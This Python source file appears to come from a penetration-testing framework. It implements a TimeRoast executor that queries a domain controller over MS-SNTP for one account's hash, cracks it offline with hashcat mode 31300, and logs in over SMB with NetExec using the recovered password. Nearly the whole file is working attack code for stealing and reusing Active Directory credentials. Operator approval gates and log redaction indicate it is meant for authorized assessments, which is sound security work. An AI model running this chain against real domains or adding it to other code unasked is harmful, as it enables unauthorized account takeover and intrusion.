"""TimeRoast one mapped RID, crack offline, and prove the resulting login."""
from __future__ import annotations

import re
import sys
import tempfile
from pathlib import Path

from .. import proof
from ..recommend import ParamSpec, values
from .base import ExecutorContext, SecretReveal, StepRecord, ValidationExecutor
from .roast import DEFAULT_WORDLIST, _RE_NXC_AUTH_OK, _RE_NXC_PWNED


_HASH = re.compile(r"^(\d+):\$sntp-ms\$[0-9a-f]{32}\$[0-9a-f]{96}$", re.I)


def _rid_error(value):
    try:
        rid = int(value)
    except (TypeError, ValueError):
        return "must be a numeric account RID"
    return None if 0 <= rid < 2**31 else "must be a numeric account RID"


def _timeout_error(value):
    try:
        timeout = float(value)
    except (TypeError, ValueError):
        return "must be between 0 and 30 seconds"
    return None if 0 < timeout <= 30 else "must be between 0 and 30 seconds"


class TimeRoastExecutor(ValidationExecutor):
    technique = "TIMEROAST"
    technique_class = "timeroast"
    terminal_kind = "authn_success"
    recovers_credentials = True
    mutating = False
    verified_recipe = False  # hash acquisition proved; crack + reauth remain unproved
    recipe_ref = ("Bounded MS-SNTP request for one mapped RID -> Hashcat 31300 "
                  "offline crack -> NetExec login as the mapped account")

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        entity = finding.entity or {}
        return [
            ParamSpec("dc_host", "target_host", "NTP-enabled domain controller.",
                      entity.get("dc_host") or finding.host or ctx.config.dc_ip,
                      "The finding host or operator-selected DC."),
            ParamSpec("rid", "free", "RID of the computer or trust account.",
                      entity.get("rid"), "Map a known account SID to its final RID.",
                      validator=_rid_error),
            ParamSpec("principal", "principal_name", "Account mapped to this RID.",
                      entity.get("principal"), "A named account is required for proof and handoff."),
            ParamSpec("reply_timeout", "free", "Seconds to wait for the NTP reply.",
                      5, "Bounded single-RID query.", validator=_timeout_error),
            ParamSpec("wordlist", "free", "Offline Hashcat wordlist.",
                      DEFAULT_WORDLIST, "Operator may select an engagement wordlist."),
            ParamSpec("reauth_target", "target_host", "Host for the final login proof.",
                      ctx.config.dc_ip, "The DC by default; must be in scope."),
        ]

    def target_identity(self, ctx, finding, params):
        return {"domain": ctx.config.domain, "principal": params["principal"].value,
                "rid": int(params["rid"].value)}

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"MS-SNTP query {v['dc_host']} for RID {v['rid']} (bounded, no range scan)",
            "hashcat -m 31300 --username <private-hash> <wordlist> (offline, opt-in)",
            f"nxc smb {v['reauth_target']} -u {v['principal']} -p *** (login proof)",
        ]

    def execute(self, ctx, finding, params):
        cfg = ctx.config
        v = values(params)
        rid = int(v["rid"])
        principal = v["principal"]
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact
        steps = []
        errors = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def finish(terminal=None, complete=False):
            artifact.update({"steps": [step.as_step() for step in steps],
                             "gate": gate, "mutation": mutation,
                             "terminal_fact": terminal, "complete": complete,
                             "errors": errors})
            return artifact

        roast_argv = [sys.executable, "-m", "purplesploit.validation.timeroast_ntp",
                      str(v["dc_host"]), "--rid", str(rid), "--timeout",
                      str(v["reply_timeout"])]
        result = ctx.runner.run(roast_argv, timeout=cfg.tool_timeout_s)
        rows = [row.strip() for row in (result.stdout or "").splitlines()
                if _HASH.fullmatch(row.strip()) and int(row.split(":", 1)[0]) == rid]
        hash_row = rows[0] if rows else None
        steps.append(StepRecord("roast", bool(hash_row),
                                ["timeroast", str(v["dc_host"]), "--rid", str(rid)],
                                result.returncode))
        if not hash_row:
            errors.append("roast_no_hash")
            return finish()
        artifact["_reveal"].append(SecretReveal(
            self.technique, "crackable_hash", str(rid), hash_row))
        private_dir = Path(tempfile.mkdtemp(prefix=f"timeroast-{rid}-", dir=out_dir))
        hashfile = private_dir / "hash"
        hashfile.touch(mode=0o600)
        hashfile.write_text(hash_row + "\n", encoding="utf-8")

        verdict = ctx.authorizer.authorize("offline_crack",
                                           {"technique": self.technique,
                                            "principal": principal})
        if verdict == "denied":
            gate.update(classifier="denied", op="offline_crack")
            errors.append("gate_denied:offline_crack")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="offline_crack")
        potfile = private_dir / "pot"
        potfile.touch(mode=0o600)
        crack_argv = ["hashcat", "-m", "31300", "--username", str(hashfile),
                      str(v["wordlist"]), "--potfile-path", str(potfile), "--quiet"]
        crack_result = ctx.runner.run(crack_argv, timeout=cfg.tool_timeout_s)
        show_argv = ["hashcat", "-m", "31300", "--username", str(hashfile),
                     "--show", "--potfile-path", str(potfile),
                     "--outfile-format", "2", "--quiet"]
        shown = ctx.runner.run(show_argv, timeout=cfg.tool_timeout_s)
        plaintext = next((line for line in (shown.stdout or "").splitlines() if line), None)
        steps.append(StepRecord("crack", bool(plaintext),
                                ["hashcat", "-m", "31300", "--username", "<private-hash>",
                                 "<wordlist>"], crack_result.returncode))
        if not plaintext:
            errors.append("crack_failed")
            return finish()
        artifact["_reveal"].append(SecretReveal(
            self.technique, "password", principal, plaintext))

        login_argv = ["nxc", "smb", str(v["reauth_target"]), "-d", cfg.domain,
                      "-u", principal, "-p", plaintext]
        login = ctx.runner.run(login_argv, timeout=cfg.tool_timeout_s)
        success = bool(_RE_NXC_PWNED.search(login.stdout or "")
                       or _RE_NXC_AUTH_OK.search(login.stdout or ""))
        steps.append(StepRecord("reauth", success,
                                ["nxc", "smb", str(v["reauth_target"]), "-d", cfg.domain,
                                 "-u", principal, "-p", "***"], login.returncode))
        if not success:
            errors.append("reauth_failed")
        terminal = proof.build_terminal_fact(
            self.terminal_kind, ok=success, impersonated=principal,
            predicate="operator-selected account authenticated with cracked TimeRoast password",
            proof_token=proof.proof_token(self.technique, cfg.domain, principal, rid,
                                          "auth" if success else "failed"))
        return finish(terminal, success)

    def revealed_secrets(self, artifact):
        return list(artifact.get("_reveal", []))
